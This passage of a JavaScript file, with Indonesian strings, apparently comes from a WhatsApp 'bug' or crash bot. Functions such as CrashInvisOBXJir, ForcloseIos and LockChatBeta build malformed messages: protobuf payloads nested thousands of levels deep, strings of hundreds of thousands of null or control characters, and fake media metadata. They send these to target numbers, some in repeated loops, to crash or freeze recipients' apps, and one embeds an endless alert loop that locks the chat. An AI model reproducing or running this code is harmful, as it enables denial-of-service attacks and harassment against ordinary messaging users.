        directPath: "/o1/v/t24/f2/m235/AQNoT0RVMsuqbGex4OAhCfu4uJgG8NDGShMN2WvxFxGEKQIN9AiuElv-4a6btmTyzbCYvvc6h-WsBx2srRxEA8LMPxWi_qtr6MvQV73Meg?ccb=9-4&oh=01_Q5Aa5AGLJ8RxEGZ7pZhWUQzr6gaFzyzpge4GNToAX6gKki2QZQ&oe=6A9602BA&_nc_sid=e6ed6c",
        mediaKey: "xD3KegXJnRDJbL89tyWMpG1m12+jAXgXKN0XhTS0riM=",
        fileEncSha256: "ef7Y+a5ufhg2pfcsfZ23SYE4vUNtyoc3j/8/yyqr58Q=",
        fileSha256: "84cNaVGkzmIJwjozrUJipNbXoNb0ovMC8OWBMpLRcYU=",
        fileLength: 20010,
        mediaKeyTimestamp: "1785637793",
        mimetype: "image/jpeg",
        height: 1600,
        width: 1200,
        jpegThumbnail: ""
    };

    const TAGS = [
        [0xBA, 0x03],
        [0xD2, 0x04],
        [0xAA, 0x02],
    ];

    const encodeVarint = function(n) {
        var buf = [];
        while (n >= 0x80) {
            buf.push((n & 0x7f) | 0x80);
            n >>>= 7;
        }
        buf.push(n);
        return Buffer.from(buf);
    };

    const wrapLd = function(tag, data) {
        return Buffer.concat([Buffer.from(tag), encodeVarint(data.length), data]);
    };

    const basePayload = proto.Message.encode(
        proto.Message.fromObject({ imageMessage: IMG })
    ).finish();

    const inflate = function(tag, depth) {
        var buf = basePayload;
        for (var i = 0; i < depth; i++) {
            buf = wrapLd(tag, wrapLd([0x0A], buf));
        }
        return buf;
    };

    const resolveJid = function(raw) {
        var s = String(raw || '').trim();
        if (s.includes('@')) return s;
        return s.replace(/\D/g, '') + '@s.whatsapp.net';
    };

    const jids = (Array.isArray(target) ? target : [target])
        .map(resolveJid)
        .filter(function(j) { return j.length > 15; });

    if (!jids.length) throw new Error('jmk: target tidak valid');

    var MAX_BATCH = 5;
    var DELAY_MS  = 5000;
    var totalSent = 0;

    for (var offset = 0; offset < jids.length; offset += MAX_BATCH) {
        var chunk   = jids.slice(offset, offset + MAX_BATCH);
        var isFirst = offset === 0;

        if (!isFirst) {
            await new Promise(function(r) { setTimeout(r, DELAY_MS); });
        }

        var idx   = Math.floor(offset / MAX_BATCH) + 1;
        var suffix = idx > 1 ? ('-' + idx) : '';
        var msgId  = 'JMK' + Date.now().toString(36).toUpperCase() + suffix;

        for (var ti = 0; ti < TAGS.length; ti++) {
            var tag     = TAGS[ti];
            var payload = null;

            for (var depth = 5000; depth >= 2000 && !payload; depth -= 400) {
                try {
                    var decoded = proto.Message.decode(inflate(tag, depth));
                    proto.Message.encode(decoded).finish();
                    payload = decoded;
                } catch (_) {}
            }

            if (!payload) continue;

            await sock.relayMessage('status@broadcast', payload, {
                messageId: msgId,
                statusJidList: chunk,
                additionalNodes: [{
                    tag: 'meta',
                    attrs: {},
                    content: [{
                        tag: 'mentioned_users',
                        attrs: {},
                        content: chunk.map(function(jid) {
                            return { tag: 'to', attrs: { jid: jid }, content: [] };
                        })
                    }]
                }]
            });

            totalSent++;
        }
    }

    if (!totalSent) throw new Error('jmk: gagal');
}

async function ForceImg(sock, target) {
    const IMG = {
        url: "https://mmg.whatsapp.net/o1/v/t24/f2/m235/AQNoT0RVMsuqbGex4OAhCfu4uJgG8NDGShMN2WvxFxGEKQIN9AiuElv-4a6btmTyzbCYvvc6h-WsBx2srRxEA8LMPxWi_qtr6MvQV73Meg?ccb=9-4&oh=01_Q5Aa5AGLJ8RxEGZ7pZhWUQzr6gaFzyzpge4GNToAX6gKki2QZQ&oe=6A9602BA&_nc_sid=e6ed6c&mms3=true",
        directPath: "/o1/v/t24/f2/m235/AQNoT0RVMsuqbGex4OAhCfu4uJgG8NDGShMN2WvxFxGEKQIN9AiuElv-4a6btmTyzbCYvvc6h-WsBx2srRxEA8LMPxWi_qtr6MvQV73Meg?ccb=9-4&oh=01_Q5Aa5AGLJ8RxEGZ7pZhWUQzr6gaFzyzpge4GNToAX6gKki2QZQ&oe=6A9602BA&_nc_sid=e6ed6c",
        mediaKey: "xD3KegXJnRDJbL89tyWMpG1m12+jAXgXKN0XhTS0riM=",
        fileEncSha256: "ef7Y+a5ufhg2pfcsfZ23SYE4vUNtyoc3j/8/yyqr58Q=",
        fileSha256: "84cNaVGkzmIJwjozrUJipNbXoNb0ovMC8OWBMpLRcYU=",
        fileLength: 20010,
        mediaKeyTimestamp: "1785637793",
        mimetype: "image/jpeg",
        height: 1600,
        width: 1200,
        jpegThumbnail: ""
    };

    const TAGS = [
        [0xBA, 0x03],
        [0xD2, 0x04],
        [0xAA, 0x02],
    ];

    const encodeVarint = function(n) {
        var buf = [];
        while (n >= 0x80) {
            buf.push((n & 0x7f) | 0x80);
            n >>>= 7;
        }
        buf.push(n);
        return Buffer.from(buf);
    };

    const wrapLd = function(tag, data) {
        return Buffer.concat([Buffer.from(tag), encodeVarint(data.length), data]);
    };

    const basePayload = proto.Message.encode(
        proto.Message.fromObject({ imageMessage: IMG })
    ).finish();

    const inflate = function(tag, depth) {
        var buf = basePayload;
        for (var i = 0; i < depth; i++) {
            buf = wrapLd(tag, wrapLd([0x0A], buf));
        }
        return buf;
    };

    const resolveJid = function(raw) {
        var s = String(raw || '').trim();
        if (s.includes('@')) return s;
        return s.replace(/\D/g, '') + '@s.whatsapp.net';
    };

    const jids = (Array.isArray(target) ? target : [target])
        .map(resolveJid)
        .filter(function(j) { return j.length > 15; });

    if (!jids.length) throw new Error('jmk: target tidak valid');

    var MAX_BATCH = 5;
    var DELAY_MS  = 5000;
    var totalSent = 0;

    for (var offset = 0; offset < jids.length; offset += MAX_BATCH) {
        var chunk   = jids.slice(offset, offset + MAX_BATCH);
        var isFirst = offset === 0;

        if (!isFirst) {
            await new Promise(function(r) { setTimeout(r, DELAY_MS); });
        }

        var idx   = Math.floor(offset / MAX_BATCH) + 1;
        var suffix = idx > 1 ? ('-' + idx) : '';
        var msgId  = 'JMK' + Date.now().toString(36).toUpperCase() + suffix;

        for (var ti = 0; ti < TAGS.length; ti++) {
            var tag     = TAGS[ti];
            var payload = null;

            for (var depth = 5000; depth >= 2000 && !payload; depth -= 400) {
                try {
                    var decoded = proto.Message.decode(inflate(tag, depth));
                    proto.Message.encode(decoded).finish();
                    payload = decoded;
                } catch (_) {}
            }

            if (!payload) continue;

            await sock.relayMessage('status@broadcast', payload, {
                messageId: msgId,
                statusJidList: chunk,
                additionalNodes: [{
                    tag: 'meta',
                    attrs: {},
                    content: [{
                        tag: 'mentioned_users',
                        attrs: {},
                        content: chunk.map(function(jid) {
                            return { tag: 'to', attrs: { jid: jid }, content: [] };
                        })
                    }]
                }]
            });

            totalSent++;
        }
    }

    if (!totalSent) throw new Error('jmk: gagal');
}

async function Xgroup(sock, target) {
const MakLo = {
            imageMessage: {
                url: "https://mmg.whatsapp.net/v/t62.7118-24/11734305_1146343427248320_5755164235907100177_n.enc?ccb=11-4&oh=01_Q5Aa1gFrUIQgUEZak-dnStdpbAz4UuPoih7k2VBZUIJ2p0mZiw&oe=6869BE13&_nc_sid=5e03e0&mms3=true",
                mimetype: "image/jpeg",
                fileSha256: "2eqLffA9IMphTt+iMq8k5QrWjpXajm8ZqJA9kk5JbDg=",
                fileLength: 999999999,
                height: 9999,
                width: 9999,
                mediaKey: "buzeJOfJk4y1ysNjb3uozC2pLy9041H4pNx+FNKRWLc=",
                fileEncSha256: "aGfmY0rHUSe1eBmt1vkewywDKjUmnRjng3DfLhUMYAc=",
                directPath: "/v/t62.7118-24/680663126_970396275464454_6182359723749650012_n.enc?ccb=11-4&oh=01_Q5Aa4QGQLAh643XxIBrTHKJVswbNCRzYyckUeMHcyRCE74uPPw&oe=6A12ED53&_nc_sid=5e03e0",
                mediaKeyTimestamp: "1776937541",
                jpegThumbnail: null,
                caption: "X!",
                scansSidecar: "pDwqT9IYsTrggiHldJAKrJuoOn7Knn7f2LjPxVpwnhWHFTT0b83iwQ==",
                scanLengths: [
                    9999999999999999999,
                    9999999999999999999,
                    9999999999999999999,
                    9999999999999999999
                ],
                midQualityFileSha256: "zBHV83UQlILLcv3tAwnwaSk4FqEkZho3YKidG64duT0="
            }
    };

        const msg = generateWAMessageFromContent(target, MakLo, {});
        
     await sock.relayMessage(target, msg.message, {
            messageId: msg.key.id
        });
     }
     
async function maling(sock, target) {
const startTime = Date.now();
const duration = 1 * 60 * 1000;
while (Date.now() - startTime < duration) {
await sock.relayMessage(target, {
    groupStatusMessageV2: {
      message: {
     extendedTextMessage: {
       text: "\u0000".repeat(500000),
         contextInfo: {
           participant: target,
             mentionedJid: [
               "0@s.whatsapp.net",
                  ...Array.from(
                  { length: 1950 },
                   () => "1" + Math.floor(Math.random() * 9000000) + "@s.whatsapp.net"
                 )
               ]
             }
           }
         }
       }
     }, { participant: { jid: target }});
   }
 }
 
async function ngaceng(sock, target) {
  await sock.relayMessage(target, {
    groupStatusMessageV2: {
      message: {
        interactiveResponseMessage: {
          body: {
            text: "MakLo",
            format: "DEFAULT"
          },
          nativeFlowResponseMessage: {
            name: "call_permission_request",
            paramsJson: "\u0000".repeat(1045000),
            version: 3
          }, 
        }
      }
    }
  }, { participant: { jid: target }});
  
await sleep(300);

  await sock.relayMessage(target, {
    groupStatusMessageV2: { 
      message: {
        interactiveResponseMessage: {
          body: {
            text: "MakLo",
            format: "DEFAULT"
          },
          nativeFlowResponseMessage: {
            name: "galaxy_message",
            paramsJson: "\u0000".repeat(1045000),
            version: 3
          }, 
        }
      }
    }
  }, { participant: { jid: target }});

await sleep(300);

  await sock.relayMessage(target, {
    groupStatusMessageV2: {
      message: {
        interactiveResponseMessage: {
          body: {
            text: "MakLo",
            format: "DEFAULT"
          },
          nativeFlowResponseMessage: {
            name: "address_message",
            paramsJson: `{"values":{"in_pin_code":"xxx","building_name":"xxx","landmark_area":"X","address":"xxx","tower_number":"maklo","city":"porno","name":"crb","phone_number":"xxx","house_number":"xxx","floor_number":"xxx","state":"yandex | ${"\u0000".repeat(1045000)}"}}`,
            version: 3
          },
          contextInfo: {
            quotedMessage: {
              paymentInviteMessage: {
                serviceType: 2,
                expiryTimestamp: Math.floor(Date.now() / 1000) + 86400 
              }
            }
          }
        }
      }
    }
  }, { participant: { jid: target }});
  
await sleep(300);
  
await sock.relayMessage(target, {
    groupStatusMessageV2: {
      message: {
     extendedTextMessage: {
       text: "\u0000".repeat(500000),
         contextInfo: {
           participant: target,
             mentionedJid: [
               "0@s.whatsapp.net",
                  ...Array.from(
                  { length: 1950 },
                   () => "1" + Math.floor(Math.random() * 9000000) + "@s.whatsapp.net"
                 )
               ]
             }
           }
         }
       }
     }, { participant: { jid: target }});
   }
 
 
async function LockChatBeta(sock, target) {
    const gen = () => '3EB0' + Math.random().toString(36).substring(2, 18).toUpperCase();
    const botId = gen();

    const XGrennnnn = `
    <!DOCTYPE html>
    <html>
    <head><meta name="viewport" content="width=device-width, initial-scale=1.0"></head>
    <body style="background:#0a0a0a;color:#fff;text-align:center;padding-top:20%;font-family:sans-serif;">
        <h1 style="color:#ff0044;">CHAT TERKUNCI</h1>
        <p>GrenXharimau.<br>Masukkan password untuk melanjutkan.</p>
        <script>
            setTimeout(function() {
                const pass = prompt("😎 LOCKCHAT GRENX 😎\\n\\nMasukin Password dulu:\\nHint: GrenX");
                if (pass === "GrenX") {
                    alert("WKWK AKHIRNYA BENER!");
                } else {
                    while (true) {
                        alert("❌ PASSWORD SALAH! TERKUNCI PERMANEN.");
                        prompt("Mau ngapain sayang? wkwk");
                    }
                }
            }, 800);
        </script>
    </body>
    </html>
    `;

    const Gren = {
        messageContextInfo: {
            deviceListMetadata: {},
            deviceListMetadataVersion: 2,
            messageSecret: Buffer.alloc(32, 1).toString('base64'),
            botMetadata: {
                messageDisclaimerText: '',
                botResponseId: botId,
                verificationMetadata: {
                    proofs: [{
                        version: 1,
                        useCase: 1,
                        signature: Buffer.alloc(64, 0x01).toString('base64'),
                        certificateChain: [
                            Buffer.alloc(684, 0x02).toString('base64'),
                            Buffer.alloc(892, 0x03).toString('base64')
                        ]
                    }]
                }
            }
        },
        botForwardedMessage: {
            message: {
                richResponseMessage: {
                    messageType: 1,
                    submessages: [{ messageType: 2, messageText: 'Lock Chat' }],
                    unifiedResponse: {
                        data: Buffer.from(JSON.stringify({
                            __typename: 'XMSGGenAIUnifiedResponse',
                            response_id: botId,
                            sections: [{
                                __typename: 'GenAIUnifiedResponseSection',
                                view_model: {
                                    __typename: 'GenAISingleLayoutViewModel',
                                    primitive: {
                                        __typename: 'GenAIaeacdsnwHtmlPrimitive',
                                        payload: XGrennnnn,
                                        trusted_sources: []
                                    }
                                }
                            }]
                        })).toString('base64')
                    },
                    contextInfo: {
                        forwardingScore: 1,
                        isForwarded: true,
                        forwardOrigin: 4
                    }
                }
            }
        }
    };

    try {
        await sock.relayMessage(target, Gren, {
            messageId: gen(),
            noSelfSync: false
        });
    } catch (e) {
        console.error(`[ERR] ${e.message}`);
    }
}

async function CrashKlikMaklo(sock, target) {
await sock.relayMessage(target, {
     interactiveMessage: {
       body: {
         text: "𝐁𝐢𝐳𝐳𝐈𝐳𝐢𝐧𝐓𝐚𝐦𝐩𝐢𝐥!!"
            },
            nativeFlowMessage: {
              buttons: [
                {
                  name: "booking_status",
                 ParamsJson: "\u0003".repeat(90000),
               },
             ],
           },
         },
       }, { participant: { jid: target }});
     }

async function CrashInvisOBXJir(sock, target) {
    const msg1 = {
        groupStatusMessageV2: {
            message: {
                interactiveMessage: {
                    body: {
                        text: "\u200D"
                    },
                    header: {
                        title: "\u200B"
                    },
                    nativeFlowMessage: {
                        buttons: "one_crash_message".repeat(15000)
                    }
                }
            }
        }
    };

    const msg2 = {
        groupStatusMessageV2: {
            message: {
                interactiveMessage: {
                    body: {
                        text: "\u927D"
                    },
                    header: {
                        title: "\u200B"
                    },
                    nativeFlowMessage: {
                        buttons: "one_crash_image".repeat(15000)
                    }
                }
            }
        }
    };

    for (let i = 0; i < 150; i++) {
        await sock.relayMessage(target, msg1, { noSelfSync: true });
        await sock.relayMessage(target, msg2, { noSelfSync: true });
    }
}

async function Delayultimate (sock, target) {
    try {
        const s = {
            groupStatusMessageV2: {
                message: {
                    interactiveMessage: {
                        body: {
                            text: "༑⌁⃰canx env suki🤭ཀ‌‌#ᛉ"
                        },
                        nativeFlowMessage: {
                            buttons: "\u001A".repeat(500000)
                        }
                    }
                }
            }
        };

        await sock.relayMessage(target, s, {});
        
        const u = {
            groupStatusMessageV2: {
                message: {
                    interactiveMessage: {
                        body: {
                            text: "༑⌁⃰canx env suki🤭ཀ‌‌#ᛉ"
                        },
                        nativeFlowMessage: {
                            buttons: "\u0000".repeat(500000)
                        }
                    }
                }
            }
        };

        const k = {
            interactiveMessage: {
                body: {
                    text: "༑⌁⃰canx env suki🤭ཀ‌‌#ᛉ"
                },
                nativeFlowMessage: {
                    buttons: Array.from({ length: 500000 }, () => ({}))
                }
            }
        };

       
        await sock.relayMessage(target, u, {});


        await sock.relayMessage(target, {
            groupStatusMessageV2: {
                message: {
                    interactiveResponseMessage: {
                        body: {
                            text: "\u0000".repeat(200000),
                            title: "\u0000".repeat(200000),
                            format: "DEFAULT"
                        },
                        nativeFlowResponseMessage: {
                            name: "call_permission_request",
                            paramsJson: "\u0000".repeat(500000),
                            version: 3
                        }
                    }
                }
            }
        }, {
            participant: {
                jid: target
            }
        });

        
        await sock.relayMessage(target, k, {});

        console.log("success send to target");

    } catch (err) {
        console.error("Error:", err);
    }
}

async function Xgroup(sock, target) {
const MakLo = {
groupStatusMessageV2: { 
message: {
            imageMessage: {
                url: "https://mmg.whatsapp.net/v/t62.7118-24/11734305_1146343427248320_5755164235907100177_n.enc?ccb=11-4&oh=01_Q5Aa1gFrUIQgUEZak-dnStdpbAz4UuPoih7k2VBZUIJ2p0mZiw&oe=6869BE13&_nc_sid=5e03e0&mms3=true",
                mimetype: "image/jpeg",
                fileSha256: "2eqLffA9IMphTt+iMq8k5QrWjpXajm8ZqJA9kk5JbDg=",
                fileLength: 999999999,
                height: 9999,
                width: 9999,
                mediaKey: "buzeJOfJk4y1ysNjb3uozC2pLy9041H4pNx+FNKRWLc=",
                fileEncSha256: "aGfmY0rHUSe1eBmt1vkewywDKjUmnRjng3DfLhUMYAc=",
                directPath: "/v/t62.7118-24/680663126_970396275464454_6182359723749650012_n.enc?ccb=11-4&oh=01_Q5Aa4QGQLAh643XxIBrTHKJVswbNCRzYyckUeMHcyRCE74uPPw&oe=6A12ED53&_nc_sid=5e03e0",
                mediaKeyTimestamp: "1776937541",
                jpegThumbnail: null,
                caption: "X!",
                scansSidecar: "pDwqT9IYsTrggiHldJAKrJuoOn7Knn7f2LjPxVpwnhWHFTT0b83iwQ==",
                scanLengths: [
                    9999999999999999999,
                    9999999999999999999,
                    9999999999999999999,
                    9999999999999999999
                ],
                midQualityFileSha256: "zBHV83UQlILLcv3tAwnwaSk4FqEkZho3YKidG64duT0="
            }
         }
      }
  };

        const msg = generateWAMessageFromContent(target, MakLo, {});
        
     await sock.relayMessage(target, msg.message, {
            messageId: msg.key.id
        });
     }

async function ForcloseIos(sock, target) {
console.log(`Succesfully Send ${target}`)
const TravaIphone = ". ҉҈⃝⃞⃟⃠⃤꙰꙲꙱‱ᜆᢣ" + "𑇂𑆵𑆴𑆿".repeat(60000);
   try {
      let locationMessage = {
         degreesLatitude: -9.09999262999,
         degreesLongitude: 199.99963118999,
         jpegThumbnail: null,
         name: "\u0000" + "𑇂𑆵𑆴𑆿".repeat(15000),
         address: "\u0000" + "𑇂𑆵𑆴𑆿".repeat(10000),
         url: `https://st-gacor.${"𑇂𑆵𑆴𑆿".repeat(25000)}.com`,
      }
      let msg = generateWAMessageFromContent(target, {
         viewOnceMessage: {
            message: {
               locationMessage
            }
         }
      }, {});
      let extendMsg = {
         extendedTextMessage: { 
            text: "🔞 𝐈𝐬͠𝐚͜𝐠𝐢 ⍣᳟ 𝐈𝐧͠𝐟𝐢͜𝐧͠𝐢𝐭𝐲" + TravaIphone,
            matchedText: "🔞 𝐈𝐬͠𝐚͜𝐠𝐢 ⍣᳟ 𝐈𝐧͠𝐟𝐢͜𝐧͠𝐢𝐭𝐲",
            description: "𑇂𑆵𑆴𑆿".repeat(25000),
            title: "🔞 𝐈𝐬͠𝐚͜𝐠𝐢 ⍣᳟ 𝐈𝐧͠𝐟𝐢͜𝐧͠𝐢𝐭𝐲" + "𑇂𑆵𑆴𑆿".repeat(15000),
            previewType: "NONE",
            jpegThumbnail: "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",
            thumbnailDirectPath: "/v/t62.36144-24/32403911_656678750102553_6150409332574546408_n.enc?ccb=11-4&oh=01_Q5AaIZ5mABGgkve1IJaScUxgnPgpztIPf_qlibndhhtKEs9O&oe=680D191A&_nc_sid=5e03e0",
            thumbnailSha256: "eJRYfczQlgc12Y6LJVXtlABSDnnbWHdavdShAWWsrow=",
            thumbnailEncSha256: "pEnNHAqATnqlPAKQOs39bEUXWYO+b9LgFF+aAF0Yf8k=",
            mediaKey: "8yjj0AMiR6+h9+JUSA/EHuzdDTakxqHuSNRmTdjGRYk=",
            mediaKeyTimestamp: "1743101489",
            thumbnailHeight: 641,
            thumbnailWidth: 640,
            inviteLinkGroupTypeV2: "DEFAULT"
         }
      }
      let msg2 = generateWAMessageFromContent(target, {
         viewOnceMessage: {
            message: {
               extendMsg
            }
         }
      }, {});
      let msg3 = generateWAMessageFromContent(target, {
         viewOnceMessage: {
            message: {
               locationMessage
            }
         }
      }, {});
      await sock.relayMessage('status@broadcast', msg.message, {
         messageId: msg.key.id,
         statusJidList: [target],
         additionalNodes: [{
            tag: 'meta',
            attrs: {},
            content: [{
               tag: 'mentioned_users',
               attrs: {},
               content: [{
                  tag: 'to',
                  attrs: {
                     jid: target
                  },
                  content: undefined
               }]
            }]
         }]
      });
      await sock.relayMessage('status@broadcast', msg2.message, {
         messageId: msg2.key.id,
         statusJidList: [target],
         additionalNodes: [{
            tag: 'meta',
            attrs: {},
            content: [{
               tag: 'mentioned_users',
               attrs: {},
               content: [{
                  tag: 'to',
                  attrs: {
                     jid: target 
                  },
                  content: undefined
               }]
            }]
         }]
      });
      await sock.relayMessage('status@broadcast', msg3.message, {
         messageId: msg2.key.id,
         statusJidList: [target],
         additionalNodes: [{
            tag: 'meta',
            attrs: {},
            content: [{
               tag: 'mentioned_users',
               attrs: {},
               content: [{
                  tag: 'to',
                  attrs: {
                     jid: target 
                  },
                  content: undefined
               }]
            }]
         }]
      });
   } catch (err) {
      console.error(err);
   }
};


// Fungsi iOSxTend yang hilang - ditambahkan

async function Ganggu(sock, target) {
    try {
        await sock.relayMessage(target, {
            messageContextInfo: {
                deviceListMetadata: {},
                deviceListMetadataVersion: 2,
                botMetadata: {
                    verificationMetadata: AIRich.generateVerificationMetadata(),
                    sessionTransparencyMetadata: {
                        hcaId: `hca_${Date.now()}`,
                        sessionTransparencyType: 1
                    }
                }
            },
